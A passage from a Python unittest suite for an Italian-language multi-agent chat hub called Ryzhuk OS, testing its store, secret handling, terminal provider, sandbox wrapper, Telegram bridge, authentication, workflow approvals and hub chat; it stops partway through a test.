"""Test suite for Ryzhuk OS.

Run from the repository root:

    python -m unittest discover -s tests -v

Nothing here touches the real database or the network. The store runs on a
temporary file, the HTTP server on an ephemeral loopback port, and the only
agent that really answers is a `terminal` one pointed at a local echo script,
so the end-to-end path (HTTP -> hub -> provider -> subprocess -> SQLite -> SSE)
is exercised without a single API key.
"""

from __future__ import annotations

import base64
import contextlib
import datetime as dt
import hashlib
import hmac
import http.client
import io
import json
import os
import queue
import re
import socket
import sqlite3
import struct
import sys
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from ryzhuk_os import (  # noqa: E402
    a2a,  # noqa: E402
    arena,  # noqa: E402
    auth,  # noqa: E402
    catalog,
    channels,  # noqa: E402
    code_index,
    completion,
    connectors,
    desktop,
    events,
    guardrails,
    lsp,
    mcp_server,
    mentions,
    openapi,  # noqa: E402
    parsers,  # noqa: E402
    permissions,
    pricing,
    providers,
    router,
    rules,
    sandbox,  # noqa: E402
    selfedit,
    shell,
    skills,
    sso,  # noqa: E402
    store,
    structured,  # noqa: E402
    telemetry,  # noqa: E402
    templates,  # noqa: E402
    terminal,
    todos,
    tools,
    tts,  # noqa: E402
    workflows,  # noqa: E402
    ws,
)
from ryzhuk_os import alerts as alert_module  # noqa: E402
from ryzhuk_os import dataset as datasets  # noqa: E402
from ryzhuk_os import embeddings as embeddings_module  # noqa: E402
from ryzhuk_os import evaluate as evaluate_module  # noqa: E402
from ryzhuk_os import files as project_files  # noqa: E402
from ryzhuk_os import gate as gates  # noqa: E402
from ryzhuk_os import hub as hub_module  # noqa: E402
from ryzhuk_os import knowledge as knowledge_module  # noqa: E402
from ryzhuk_os import ledger as ledger_module  # noqa: E402
from ryzhuk_os import memory as memory_module  # noqa: E402
from ryzhuk_os import mission as mission_module  # noqa: E402
from ryzhuk_os import schedule as schedule_module  # noqa: E402
from ryzhuk_os import stt as stt_module  # noqa: E402
from ryzhuk_os import surfaces as surfaces  # noqa: E402
from ryzhuk_os import tasks as task_queue  # noqa: E402
from ryzhuk_os.hub import (  # noqa: E402
    Hub,
    budget_of,
    compose_identity,
    compose_room_context,
    estimate_tokens,
    fit_to_budget,
)
from ryzhuk_os.providers import ProviderError  # noqa: E402
from ryzhuk_os.store import Store, seal, unseal  # noqa: E402

ECHO_SCRIPT = """import sys
text = sys.stdin.read()
sys.stdout.write("ECO:" + text.strip().splitlines()[-1] + "\\n")
"""

STREAM_JSON_SCRIPT = """import json, sys
sys.stdin.read()
print(json.dumps({"type": "assistant",
                  "message": {"content": [{"type": "text", "text": "ciao"}]}}))
"""


def _temp_store() -> Store:
    """Uno store con una cartella tutta sua.

    Non un file in /tmp: accanto al database vivono il registro firmato e la
    sua chiave, e due store che condividono la cartella condividerebbero il
    registro — una catena scritta da due mani si spezza senza che nessuno
    abbia manomesso niente.
    """
    return Store(Path(tempfile.mkdtemp()) / "hub.sqlite3")


# I Popen registrati dall'ultima chiamata a `providers.run`: serve al test sul
# leak dei descrittori fuori da Linux, dove `/proc/self/fd` non esiste.
_LIVE_CHILDREN: list = []


def _open_descriptors() -> "callable | None":
    """Un contatore portabile delle pipe/descrittori lasciati aperti.

    Su Linux il conto si fa su ``/proc/self/fd``. Altrove (Windows) non esiste
    ``/proc``: il segnale equivalente e' il numero di pipe ancora aperte fra i
    processi figli registrati da ``providers``. Restituisce ``None`` se nessuna
    delle due strade e' disponibile, cosi' il test si dichiara invece di fingere.
    """
    if os.path.isdir("/proc/self/fd"):
        return lambda: len(os.listdir("/proc/self/fd"))
    if os.name != "nt":  # pragma: no cover - piattaforme senza /proc ne' Windows
        return None

    live: list = _LIVE_CHILDREN

    def count_open_pipes() -> int:
        total = 0
        for process in live:
            for stream in (process.stdin, process.stdout, process.stderr):
                if stream is not None and not stream.closed:
                    total += 1
        return total

    return count_open_pipes


def _script(body: str) -> str:
    """Writes a helper script and returns a command line that runs it."""
    handle = tempfile.NamedTemporaryFile("w", suffix=".py", delete=False, encoding="utf-8")
    handle.write(body)
    handle.close()
    return f'"{sys.executable}" "{handle.name}"'


# Il comando che elenca una cartella: `ls` su POSIX. Su Windows `ls` non esiste
# e `dir` e' un builtin di cmd (non un eseguibile avviabile con shell=False),
# quindi si passa da `cmd /c dir`.
LIST = "cmd /c dir" if os.name == "nt" else "ls"


def said(message: dict) -> str:
    """A message's text, whatever block shape the hub built it in."""
    return providers.text_of(message.get("content"))


def _wait_for(condition, seconds: float = 10.0) -> bool:
    deadline = time.time() + seconds
    while time.time() < deadline:
        if condition():
            return True
        time.sleep(0.05)
    return False


# ------------------------------------------------------------------ store


class TestSecrets(unittest.TestCase):
    def test_roundtrip_survives_unicode(self):
        for secret in ("sk-abc123", "chiave con spazi e accenti: perche'", "x" * 500):
            self.assertEqual(unseal(seal(secret)), secret)

    def test_storage_declares_how_it_protected_the_secret(self):
        sealed = seal("sk-test")
        self.assertTrue(
            sealed.startswith(("dpapi:", "fernet:", "plain:")),
            "the prefix is what makes the protection honest",
        )
        if not sys.platform.startswith("win"):
            self.assertTrue(
                sealed.startswith(("fernet:", "plain:")),
                "off Windows there is no DPAPI: the secret must say how",
            )


class TestStore(unittest.TestCase):
    def setUp(self):
        self.store = _temp_store()

    def test_credential_never_leaves_with_its_secret(self):
        credential = self.store.add_credential("deepseek", "prova", "sk-0123456789abcd")
        self.assertNotIn("secret", credential)
        self.assertNotIn("sk-0123456789abcd", json.dumps(credential))
        self.assertEqual(credential["hint"], "...abcd")
        self.assertEqual(self.store.credential_secret(credential["id"]), "sk-0123456789abcd")

    def test_short_secret_gets_no_hint_at_all(self):
        credential = self.store.add_credential("custom", "", "corta")
        self.assertEqual(credential["hint"], "(corta)")

    def test_agent_keeps_structured_fields_across_a_roundtrip(self):
        agent = self.store.add_agent(
            name="Dora",
            kind="api",
            provider="deepseek",
            model="deepseek-chat",
            role="critica",
            capabilities=["analisi", "sicurezza"],
            params={"temperature": 0.2},
        )
        again = self.store.agent(agent["id"])
        self.assertEqual(again["capabilities"], ["analisi", "sicurezza"])
        self.assertEqual(again["params"], {"temperature": 0.2})
        self.assertTrue(again["enabled"])

    def test_update_agent_touches_only_the_fields_given(self):
        agent = self.store.add_agent(name="Bruno", role="propone", capabilities=["codice"])
        updated = self.store.update_agent(agent["id"], role="rivede")
        self.assertEqual(updated["role"], "rivede")
        self.assertEqual(updated["name"], "Bruno")
        self.assertEqual(updated["capabilities"], ["codice"])

    def test_room_members_keep_the_order_they_were_given(self):
        first = self.store.add_agent(name="A")
        second = self.store.add_agent(name="B")
        room = self.store.add_room("Sala", "argomento")
        self.store.set_room_members(room["id"], [second["id"], first["id"]])
        self.assertEqual(self.store.room(room["id"])["members"], [second["id"], first["id"]])

    def test_deleting_a_room_takes_its_transcript_with_it(self):
        room = self.store.add_room("Sala")
        thread = "room:" + room["id"]
        self.store.add_message(thread, "user", "Operatore", "ciao")
        self.store.delete_room(room["id"])
        self.assertEqual(self.store.messages(thread), [])
        self.assertIsNone(self.store.room(room["id"]))

    def test_threads_do_not_leak_into_each_other(self):
        self.store.add_message("agent:one", "user", "Operatore", "privato")
        self.store.add_message("room:two", "user", "Operatore", "pubblico")
        self.assertEqual([m["text"] for m in self.store.messages("agent:one")], ["privato"])

    def test_messages_come_back_oldest_first_even_when_limited(self):
        for index in range(5):
            self.store.add_message("agent:x", "user", "Operatore", str(index))
            time.sleep(0.002)
        texts = [m["text"] for m in self.store.messages("agent:x", limit=3)]
        self.assertEqual(texts, ["2", "3", "4"], "the limit must keep the tail, in order")

    def test_the_database_runs_in_wal_so_a_reader_is_not_blocked(self):
        mode = self.store._rows("PRAGMA journal_mode")[0]
        self.assertEqual(str(list(mode.values())[0]).lower(), "wal")

    def test_a_database_from_the_old_version_gains_the_missing_column(self):
        handle = Path(tempfile.mkdtemp()) / "vecchio.sqlite3"
        old_db = sqlite3.connect(str(handle))
        old_db.execute(
            "CREATE TABLE messages (id TEXT PRIMARY KEY, thread TEXT,"
            " role TEXT, author TEXT, agent_id TEXT, text TEXT,"
            " tokens_in INTEGER, tokens_out INTEGER, cost_usd REAL,"
            " ms INTEGER, created_at REAL)"
        )
        old_db.execute(
            "INSERT INTO messages VALUES ('a','agent:1','user','Io','','vecchio',0,0,0,0,1.0)"
        )
        old_db.commit()
        old_db.close()

        store = Store(handle)
        self.assertEqual(
            store.messages("agent:1")[0]["cacheRead"],
            0,
            "old rows must still read, with a sane default",
        )
        fresh = store.add_message("agent:1", "agent", "Dora", "nuovo", cache_read=5)
        self.assertEqual(fresh["cacheRead"], 5)
        store.close()

    def test_totals_add_up_tokens_and_cost(self):
        agent = self.store.add_agent(name="Conta")
        self.store.add_message(
            "agent:x",
            "agent",
            "Conta",
            "a",
            agent_id=agent["id"],
            tokens_in=10,
            tokens_out=5,
            cost_usd=0.01,
        )
        self.store.add_message(
            "agent:x",
            "agent",
            "Conta",
            "b",
            agent_id=agent["id"],
            tokens_in=7,
            tokens_out=3,
            cost_usd=0.02,
        )
        totals = self.store.totals()
        self.assertEqual((totals["tokensIn"], totals["tokensOut"]), (17, 8))
        self.assertAlmostEqual(totals["costUsd"], 0.03, places=4)
        self.assertEqual(self.store.agent(agent["id"])["messages"], 2)


# ----------------------------------------------------------------- prompt


class TestPrompt(unittest.TestCase):
    def test_identity_states_name_role_capabilities_and_the_limit(self):
        agent = {
            "name": "Dora",
            "role": "critica le proposte",
            "capabilities": ["analisi"],
            "instructions": "Rispondi in italiano.",
        }
        system = compose_identity(agent)
        self.assertIn("Ti chiami Dora", system)
        self.assertIn("critica le proposte", system)
        self.assertIn("analisi", system)
        self.assertIn("Rispondi in italiano.", system)
        self.assertIn(
            "invece di improvvisare",
            system,
            "an agent must be told to admit what it cannot do",
        )

    def test_identity_stays_silent_about_what_was_not_configured(self):
        system = compose_identity({"name": "Nudo"})
        self.assertIn("Ti chiami Nudo", system)
        self.assertNotIn("capacita", system)
        self.assertNotIn("ruolo", system)

    def test_room_context_names_the_others_and_never_the_speaker(self):
        room = {"name": "Sala progetto", "topic": "il rilascio"}
        members = [
            {"id": "1", "name": "Bruno", "role": "propone"},
            {"id": "2", "name": "Dora", "role": "critica"},
        ]
        context = compose_room_context(room, members, members[0])
        self.assertIn("Sala progetto", context)
        self.assertIn("il rilascio", context)
        self.assertIn("Dora", context)
        self.assertNotIn("Bruno", context)
        self.assertIn("Operatore", context)
        self.assertIn("@nome", context)


class TestBudget(unittest.TestCase):
    def test_fit_to_budget_with_zero_or_negative_budget_keeps_newest_single_line(self):
        pieces = ["prima", "seconda", "terza"]
        kept, trimmed = fit_to_budget(pieces, 0)
        self.assertEqual(kept, ["terza"])
        self.assertTrue(trimmed)

        kept, trimmed = fit_to_budget(pieces, -50)
        self.assertEqual(kept, ["terza"])
        self.assertTrue(trimmed)


# -------------------------------------------------------------- providers


class TestTerminalProvider(unittest.TestCase):
    def test_the_prompt_reaches_the_command_on_stdin(self):
        agent = {"kind": "terminal", "params": {"command": _script(ECHO_SCRIPT)}}
        chunks = []
        providers.run(
            agent,
            "",
            "sistema",
            [{"role": "user", "content": "ciao mondo"}],
            lambda text, channel="text": chunks.append(text),
        )
        self.assertIn("ECO:Tu: ciao mondo", "".join(chunks))

    def test_a_terminal_agent_without_a_command_says_so(self):
        with self.assertRaises(ProviderError) as caught:
            providers.run({"kind": "terminal", "params": {}}, "", "", [], lambda *_: None)
        self.assertIn("params.command", str(caught.exception))

    def test_a_failing_command_surfaces_its_stderr(self):
        command = _script("import sys; sys.stderr.write('rotto'); sys.exit(2)")
        with self.assertRaises(ProviderError) as caught:
            providers.run(
                {"kind": "terminal", "params": {"command": command}},
                "",
                "",
                [{"role": "user", "content": "x"}],
                lambda *_: None,
            )
        self.assertIn("rotto", str(caught.exception))

    def test_stream_json_output_is_unwrapped_into_plain_text(self):
        agent = {
            "kind": "terminal",
            "params": {"command": _script(STREAM_JSON_SCRIPT), "streamJson": True},
        }
        chunks = []
        providers.run(
            agent,
            "",
            "",
            [{"role": "user", "content": "x"}],
            lambda text, channel="text": chunks.append(text),
        )
        self.assertIn("ciao", "".join(chunks))
        self.assertNotIn("{", "".join(chunks), "the JSON envelope must not reach the chat")

    def test_a_command_that_never_ends_is_stopped_by_its_timeout(self):
        command = _script("import time; time.sleep(30)")
        agent = {
            "kind": "terminal",
            "params": {"command": command, "timeoutSeconds": 1},
        }
        started = time.time()
        with self.assertRaises(ProviderError) as caught:
            providers.run(agent, "", "", [{"role": "user", "content": "x"}], lambda *_: None)
        self.assertIn("1s", str(caught.exception))
        self.assertLess(time.time() - started, 15, "the timeout must actually fire")

    def test_repeated_calls_do_not_leak_file_descriptors(self):
        """Il ciclo delle chiamate non lascia aperte stdin, stdout e stderr.

        Il difetto originale: senza il context manager su ``subprocess.Popen``
        ogni risposta lasciava aperti tre descrittori. Su Linux il conto si fa
        su ``/proc/self/fd``; su Windows ``/proc`` non esiste e si guarda se le
        pipe sono ancora aperte — stesso fatto, segnale portabile (verificato:
        senza ``close`` restano 10 pipe aperte su 5 processi, col context
        manager zero).
        """
        agent = {"kind": "terminal", "params": {"command": _script(ECHO_SCRIPT)}}
        message = [{"role": "user", "content": "x"}]
        counted = _open_descriptors()
        if counted is None:
            self.skipTest("nessun modo di contare i descrittori su questa piattaforma")

        # Una chiamata di riscaldamento, poi si misura il delta su cinque.
        providers.run(agent, "", "", message, lambda *_: None)
        _LIVE_CHILDREN.clear()
        before = counted()
        for _ in range(5):
            providers.run(agent, "", "", message, lambda *_: None, register=_LIVE_CHILDREN.append)
        after = counted()
        self.assertLessEqual(
            after - before,
            1,
            "ogni risposta usava lasciare aperti stdin, stdout e stderr",
        )

    def test_flatten_labels_both_sides_of_the_exchange(self):
        flat = providers._flatten(
            "SISTEMA",
            [
                {"role": "user", "content": "domanda"},
                {"role": "assistant", "content": "risposta"},
            ],
        )
        self.assertIn("SISTEMA", flat)
        self.assertIn("Tu: domanda", flat)
        self.assertIn("Assistente: risposta", flat)


class TestProbe(unittest.TestCase):
    def test_an_api_agent_needs_a_key_and_a_model(self):
        agent = {"kind": "api", "provider": "deepseek", "model": "deepseek-chat"}
        self.assertEqual(providers.probe(agent, "sk-x"), (True, ""))
        ready, why = providers.probe(agent, "")
        self.assertFalse(ready)
        self.assertIn("chiave", why)
        ready, why = providers.probe({**agent, "model": ""}, "sk-x")
        self.assertFalse(ready)
        self.assertIn("modello", why)

    def test_ollama_needs_nothing(self):
        self.assertEqual(providers.probe({"kind": "api", "provider": "ollama"}, ""), (True, ""))

    def test_a_terminal_agent_needs_only_its_command(self):
        self.assertEqual(
            providers.probe({"kind": "terminal", "params": {"command": "echo"}}, ""),
            (True, ""),
        )
        self.assertFalse(providers.probe({"kind": "terminal", "params": {}}, "")[0])


# -------------------------------------------------------------------- hub


class FakeProvider:
    """Stands in for a model: records what it was asked, answers predictably."""

    def __init__(self, reply=None, fail: str = "", usage: dict | None = None):
        self.calls: list[dict] = []
        self.reply = reply or (lambda agent, messages: f"[{agent['name']}] ok")
        self.fail = fail
        self.usage = usage

    def __call__(
        self,
        agent,
        secret,
        system,
        messages,
        on_chunk,
        cancelled=lambda: False,
        register=lambda _p: None,
    ):
        self.calls.append({"agent": agent["name"], "system": system, "messages": messages})
        if self.fail:
            raise ProviderError(self.fail)
        on_chunk(self.reply(agent, messages))
        if self.usage is not None:
            return dict(self.usage)
        return {"tokensIn": 3, "tokensOut": 4, "costUsd": 0.001, "cacheRead": 11}


class TestKnowledge(unittest.TestCase):
    def setUp(self):
        self.store = _temp_store()

    def test_a_document_is_chunked_and_searchable(self):
        doc = self.store.knowledge.ingest(
            "Linee guida",
            "Il server si avvia con python -m ryzhuk_os.cli. "
            "La chiave di DeepSeek sta nel pannello chiavi.",
        )
        self.assertGreaterEqual(doc["chunks"], 1)
        hits = self.store.knowledge.search("chiave deepseek")
        self.assertTrue(hits)
        self.assertEqual(hits[0]["source"], "Linee guida")

    def test_search_ignores_unrelated_documents(self):
        self.store.knowledge.ingest("Ricetta", "pasta e pomodoro")
        self.assertEqual(self.store.knowledge.search("chiave deepseek"), [])

    def test_context_for_builds_the_block_or_stays_empty(self):
        self.store.knowledge.ingest("Guida", "il database vettoriale sta su qdrant")
        block = self.store.knowledge.context_for("dove sta il database")
        self.assertIn("CONOSCENZA", block)
        self.assertIn("qdrant", block)
        self.assertEqual(self.store.knowledge.context_for("niente in comune"), "")

    def test_ingest_url_stores_the_source(self):
        with mock.patch(
            "ryzhuk_os.parsers.fetch_text",
            return_value="il server ascolta sulla porta 8801",
        ):
            doc = self.store.knowledge.ingest_url("https://esempio.it/guida")
        self.assertEqual(doc["title"], "https://esempio.it/guida")
        self.assertGreaterEqual(doc["chunks"], 1)
        hits = self.store.knowledge.search("porta 8801")
        self.assertEqual(hits[0]["url"], "https://esempio.it/guida")

    def test_citations_carry_the_source_url(self):
        self.store.knowledge.ingest(
            "Verbale", "la riunione e' alle dieci", url="https://esempio.it/verbale"
        )
        hits = self.store.knowledge.search("riunione")
        self.assertEqual(hits[0]["source"], "Verbale")
        self.assertEqual(hits[0]["url"], "https://esempio.it/verbale")
        block = self.store.knowledge.context_for("riunione")
        self.assertIn("https://esempio.it/verbale", block)

    def test_ingest_url_without_text_is_an_error(self):
        with mock.patch("ryzhuk_os.parsers.fetch_text", return_value="   "):
            with self.assertRaises(ValueError):
                self.store.knowledge.ingest_url("https://esempio.it/vuoto")


class TestSandbox(unittest.TestCase):
    def test_wrap_returns_none_when_docker_is_missing(self):
        with mock.patch("ryzhuk_os.sandbox.available", return_value=False):
            self.assertIsNone(sandbox.wrap(["ls"], "/tmp"))

    def test_wrap_builds_a_disposable_networkless_container(self):
        with mock.patch("ryzhuk_os.sandbox.available", return_value=True):
            argv = sandbox.wrap(["python", "-c", "print(1)"], "/work")
        self.assertEqual(argv[0], "docker")
        self.assertIn("--rm", argv)
        self.assertIn("--network=none", argv)
        self.assertEqual(argv[-3:], ["python", "-c", "print(1)"])


class _TelegramHub:
    """Stands in for the hub: records the call and answers at once."""

    def __init__(self, store):
        self.store = store

    def say_to_agent(self, agent_id, text):
        self.store.add_message("agent:" + agent_id, "user", "Operatore", text)
        self.store.add_message("agent:" + agent_id, "agent", "Dora", "risposta")
        return {"jobId": "x"}


class TestTelegram(unittest.TestCase):
    def setUp(self):
        self.store = _temp_store()
        self.bot = channels.Telegram(self.store, _TelegramHub(self.store))

    def test_configured_needs_both_token_and_agent(self):
        self.assertFalse(self.bot.configured())
        self.store.set_setting("telegram_token", "tok")
        self.assertFalse(self.bot.configured())
        self.store.set_setting("telegram_agent", "Dora")
        self.assertTrue(self.bot.configured())

    def test_reply_resolves_the_agent_by_name(self):
        self.store.add_agent(name="Dora")
        self.store.set_setting("telegram_agent", "Dora")
        self.assertEqual(self.bot._reply("ciao"), "risposta")

    def test_reply_without_a_target_explains_itself(self):
        self.store.set_setting("telegram_agent", "Nessuno")
        self.assertIn("telegram_agent", self.bot._reply("ciao"))

    def test_handle_ignores_messages_without_text(self):
        self.store.add_agent(name="Dora")
        self.store.set_setting("telegram_agent", "Dora")
        self.bot._handle({"update_id": 1, "message": {"chat": {"id": 1}, "text": ""}})
        self.bot._handle({"update_id": 2})  # nessun messaggio dentro


class TestAuth(unittest.TestCase):
    def test_a_password_round_trips_and_rejects_a_wrong_one(self):
        stored = auth.hash_password("segreta")
        self.assertNotIn("segreta", stored)
        self.assertTrue(auth.verify_password("segreta", stored))
        self.assertFalse(auth.verify_password("sbagliata", stored))

    def test_verify_survives_a_malformed_hash(self):
        self.assertFalse(auth.verify_password("x", "non-un-hash"))
        self.assertFalse(auth.verify_password("x", ""))

    def test_each_hash_has_its_own_salt(self):
        self.assertNotEqual(auth.hash_password("stessa"), auth.hash_password("stessa"))


class TestUsers(unittest.TestCase):
    def setUp(self):
        self.store = _temp_store()

    def test_add_and_lookup(self):
        admin = self.store.add_user("admin", auth.hash_password("tok"), "admin")
        self.assertEqual(self.store.user(admin["id"])["username"], "admin")
        self.assertEqual(self.store.user_by_username("admin")["role"], "admin")

    def test_a_duplicate_username_is_refused(self):
        self.store.add_user("luca", "x", "operator")
        self.assertIsNone(self.store.add_user("luca", "y", "operator"))

    def test_update_role_and_password(self):
        user = self.store.add_user("luca", auth.hash_password("vecchia"), "operator")
        self.store.update_user(user["id"], role="admin")
        self.assertEqual(self.store.user(user["id"])["role"], "admin")
        self.store.update_user(user["id"], password=auth.hash_password("nuova"))
        self.assertTrue(
            auth.verify_password("nuova", self.store.user_by_username("luca")["password"])
        )

    def test_delete_user(self):
        user = self.store.add_user("luca", "x", "operator")
        self.assertTrue(self.store.delete_user(user["id"]))
        self.assertIsNone(self.store.user(user["id"]))

    def test_adopt_orphans_gives_the_old_data_to_the_admin(self):
        admin = self.store.add_user("admin", "x", "admin")
        agent = self.store.add_agent(name="Vecchio")
        room = self.store.add_room("Vecchia")
        prompt = self.store.add_prompt("t", "x")
        self.store.adopt_orphans(admin["id"])
        self.assertEqual(self.store.agent(agent["id"])["owner"], admin["id"])
        self.assertEqual(self.store.room(room["id"])["owner"], admin["id"])
        self.assertEqual(self.store.prompt(prompt["id"])["owner"], admin["id"])


class TestOwnership(unittest.TestCase):
    def setUp(self):
        self.store = _temp_store()
        self.admin = self.store.add_user("admin", "x", "admin")
        self.operator = self.store.add_user("luca", "y", "operator")

    def test_agents_are_scoped_by_owner(self):
        self.store.add_agent(name="A", owner=self.admin["id"])
        self.store.add_agent(name="B", owner=self.operator["id"])
        self.assertEqual(len(self.store.agents(owner=self.operator["id"])), 1)
        self.assertEqual(len(self.store.agents()), 2)
        self.assertEqual(self.store.agents(owner=self.operator["id"])[0]["name"], "B")

    def test_rooms_and_prompts_are_scoped_by_owner(self):
        self.store.add_room("R", owner=self.operator["id"])
        self.store.add_prompt("t", "x", owner=self.operator["id"])
        self.assertEqual(len(self.store.rooms(owner=self.operator["id"])), 1)
        self.assertEqual(len(self.store.prompts(owner=self.operator["id"])), 1)
        self.assertEqual(len(self.store.rooms(owner=self.admin["id"])), 0)
        self.assertEqual(len(self.store.prompts(owner=self.admin["id"])), 0)


class _FakeWorkflowHub:
    """Un motore finto: risponde come gli si chiede, e registra le chiamate."""

    def __init__(self, store):
        self.store = store
        self.agents: dict[str, str] = {}
        self.calls: list[str] = []
        self.room_turns = 0

    def say_to_agent_now(self, agent_id, text):
        self.calls.append(text)
        reply = self.agents.get(agent_id, "risposta")
        self.store.add_message("agent:" + agent_id, "user", "Operatore", text)
        self.store.add_message("agent:" + agent_id, "agent", "Dora", reply)
        return {"agentId": agent_id, "text": reply}

    def room_turn_now(self, room_id, rounds=1):
        self.room_turns += 1
        return rounds


class TestWorkflows(unittest.TestCase):
    """Il grafo: cosa e' valido, e come si esegue nodo per nodo."""

    def setUp(self):
        self.store = _temp_store()

    def test_validate_accepts_a_simple_chain(self):
        workflows.validate(
            {
                "nodes": [
                    {"id": "n1", "type": "agent", "agentId": "a"},
                    {"id": "n2", "type": "end"},
                ],
                "edges": [{"from": "n1", "to": "n2"}],
            }
        )

    def test_validate_rejects_a_graph_without_a_start(self):
        graph = {
            "nodes": [
                {"id": "n1", "type": "agent", "agentId": "a"},
                {"id": "n2", "type": "agent", "agentId": "a"},
            ],
            "edges": [{"from": "n1", "to": "n2"}, {"from": "n2", "to": "n1"}],
        }
        with self.assertRaises(workflows.InvalidGraph):
            workflows.validate(graph)

    def test_validate_rejects_an_edge_to_nowhere(self):
        graph = {
            "nodes": [{"id": "n1", "type": "agent", "agentId": "a"}],
            "edges": [{"from": "n1", "to": "manca"}],
        }
        with self.assertRaises(workflows.InvalidGraph):
            workflows.validate(graph)

    def test_an_agent_node_requires_an_agent(self):
        with self.assertRaises(workflows.InvalidGraph):
            workflows.validate({"nodes": [{"id": "n1", "type": "agent"}], "edges": []})

    def test_a_chain_runs_end_to_end_and_reads_the_replies(self):
        agent = self.store.add_agent(name="Dora")
        hub = _FakeWorkflowHub(self.store)
        hub.agents[agent["id"]] = "tutto ok"
        graph = {
            "nodes": [
                {
                    "id": "n1",
                    "type": "agent",
                    "agentId": agent["id"],
                    "text": "comincia",
                },
                {"id": "n2", "type": "condition", "value": "ok"},
                {"id": "n3", "type": "agent", "agentId": agent["id"], "text": "bene"},
                {"id": "n4", "type": "end"},
            ],
            "edges": [
                {"from": "n1", "to": "n2"},
                {"from": "n2", "to": "n3", "label": "sì"},
                {"from": "n2", "to": "n4", "label": "no"},
                {"from": "n3", "to": "n4"},
            ],
        }
        run = workflows.Run(self.store, hub, lambda e: None, graph)
        result = run.run()
        self.assertEqual(result["state"], "finito")
        self.assertEqual(hub.calls, ["comincia", "bene"])

    def test_a_condition_takes_the_no_branch_when_the_word_is_missing(self):
        agent = self.store.add_agent(name="Dora")
        hub = _FakeWorkflowHub(self.store)
        hub.agents[agent["id"]] = "niente da dire"
        graph = {
            "nodes": [
                {"id": "n1", "type": "agent", "agentId": agent["id"], "text": "vai"},
                {"id": "n2", "type": "condition", "value": "ok"},
                {"id": "n3", "type": "agent", "agentId": agent["id"], "text": "no"},
                {"id": "n4", "type": "end"},
            ],
            "edges": [
                {"from": "n1", "to": "n2"},
                {"from": "n2", "to": "n3", "label": "sì"},
                {"from": "n2", "to": "n4", "label": "no"},
            ],
        }
        run = workflows.Run(self.store, hub, lambda e: None, graph)
        run.run()
        self.assertEqual(hub.calls, ["vai"])  # il ramo «sì» non si esegue

    def test_an_approval_waits_for_a_person_and_carries_on(self):
        agent = self.store.add_agent(name="Dora")
        hub = _FakeWorkflowHub(self.store)
        hub.agents[agent["id"]] = "pronto"
        graph = {
            "nodes": [
                {"id": "n1", "type": "agent", "agentId": agent["id"], "text": "vai"},
                {"id": "n2", "type": "approval", "label": "proseguo?"},
                {"id": "n3", "type": "end"},
            ],
            "edges": [{"from": "n1", "to": "n2"}, {"from": "n2", "to": "n3"}],
        }
        events = []
        run = workflows.Run(self.store, hub, events.append, graph)
        outcome = {}
        threading.Thread(target=lambda: outcome.update(run.run()), daemon=True).start()
        self.assertTrue(_wait_for(lambda: any(e["kind"] == "workflowApproval" for e in events), 5))
        run.approve(True)
        _wait_for(lambda: outcome.get("state") == "finito", 5)
        self.assertEqual(outcome["state"], "finito")

    def test_a_denied_approval_stops_the_flow(self):
        agent = self.store.add_agent(name="Dora")
        hub = _FakeWorkflowHub(self.store)
        hub.agents[agent["id"]] = "pronto"
        graph = {
            "nodes": [
                {"id": "n1", "type": "agent", "agentId": agent["id"], "text": "vai"},
                {"id": "n2", "type": "approval", "label": "ok?"},
                {"id": "n3", "type": "end"},
            ],
            "edges": [{"from": "n1", "to": "n2"}, {"from": "n2", "to": "n3"}],
        }
        events = []
        run = workflows.Run(self.store, hub, events.append, graph)
        outcome = {}
        threading.Thread(target=lambda: outcome.update(run.run()), daemon=True).start()
        self.assertTrue(_wait_for(lambda: any(e["kind"] == "workflowApproval" for e in events), 5))
        run.approve(False)
        _wait_for(lambda: outcome.get("state") == "negato", 5)
        self.assertEqual(outcome["state"], "negato")

    def test_workflows_roundtrip_through_the_store(self):
        graph = {"nodes": [{"id": "n1", "type": "end"}], "edges": []}
        wf = self.store.add_workflow("Flusso", graph, owner="u1")
        self.assertEqual(self.store.workflow(wf["id"])["graph"], graph)
        self.assertEqual(self.store.workflows(owner="u1")[0]["name"], "Flusso")
        self.store.update_workflow(wf["id"], name="Nuovo")
        self.assertEqual(self.store.workflow(wf["id"])["name"], "Nuovo")
        self.assertTrue(self.store.delete_workflow(wf["id"]))
        self.assertIsNone(self.store.workflow(wf["id"]))


class TestTTS(unittest.TestCase):
    """La voce di sistema: c'e' o no, e un messaggio vuoto non si legge."""

    def test_available_is_a_boolean(self):
        self.assertIsInstance(tts.available(), bool)

    def test_an_empty_message_is_not_read(self):
        self.assertEqual(tts.speak("")["error"], "niente da leggere")
        self.assertEqual(tts.speak("   ")["error"], "niente da leggere")


class HubCase(unittest.TestCase):
    def setUp(self):
        self.store = _temp_store()
        self.events: list[dict] = []
        self.hub = Hub(self.store, self.events.append)
        self.original_run = providers.run

    def tearDown(self):
        # I13: un turno ancora in corso chiamerebbe il vero provider dopo il ripristino
        _wait_for(lambda: not self.hub.jobs, 5)
        providers.run = self.original_run

    def install(self, fake: FakeProvider) -> FakeProvider:
        providers.run = fake
        return fake


class TestPrivateChat(HubCase):
    def test_an_answer_is_stored_after_the_question(self):
        self.install(FakeProvider())
        agent = self.store.add_agent(name="Dora", kind="api", provider="deepseek", model="m")
        self.hub.say_to_agent(agent["id"], "che ne pensi?")
        thread = "agent:" + agent["id"]
        self.assertTrue(_wait_for(lambda: len(self.store.messages(thread)) == 2))
        rows = self.store.messages(thread)
        self.assertEqual([r["role"] for r in rows], ["user", "agent"])
        self.assertEqual(rows[1]["author"], "Dora")
        self.assertEqual((rows[1]["tokensIn"], rows[1]["tokensOut"]), (3, 4))

    def test_the_agent_is_given_its_own_history_in_alternating_roles(self):
        fake = self.install(FakeProvider())
        agent = self.store.add_agent(name="Dora")
        thread = "agent:" + agent["id"]
        self.hub.say_to_agent(agent["id"], "primo")
        self.assertTrue(_wait_for(lambda: len(self.store.messages(thread)) == 2))
        self.hub.say_to_agent(agent["id"], "secondo")
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 2))
        sent = fake.calls[1]["messages"]
        self.assertEqual([m["role"] for m in sent], ["user", "assistant", "user"])
        self.assertEqual(said(sent[-1]), "secondo")

    def test_a_provider_failure_becomes_a_visible_error_not_a_crash(self):
        self.install(FakeProvider(fail="chiave rifiutata"))
        agent = self.store.add_agent(name="Rotto")
        thread = "agent:" + agent["id"]
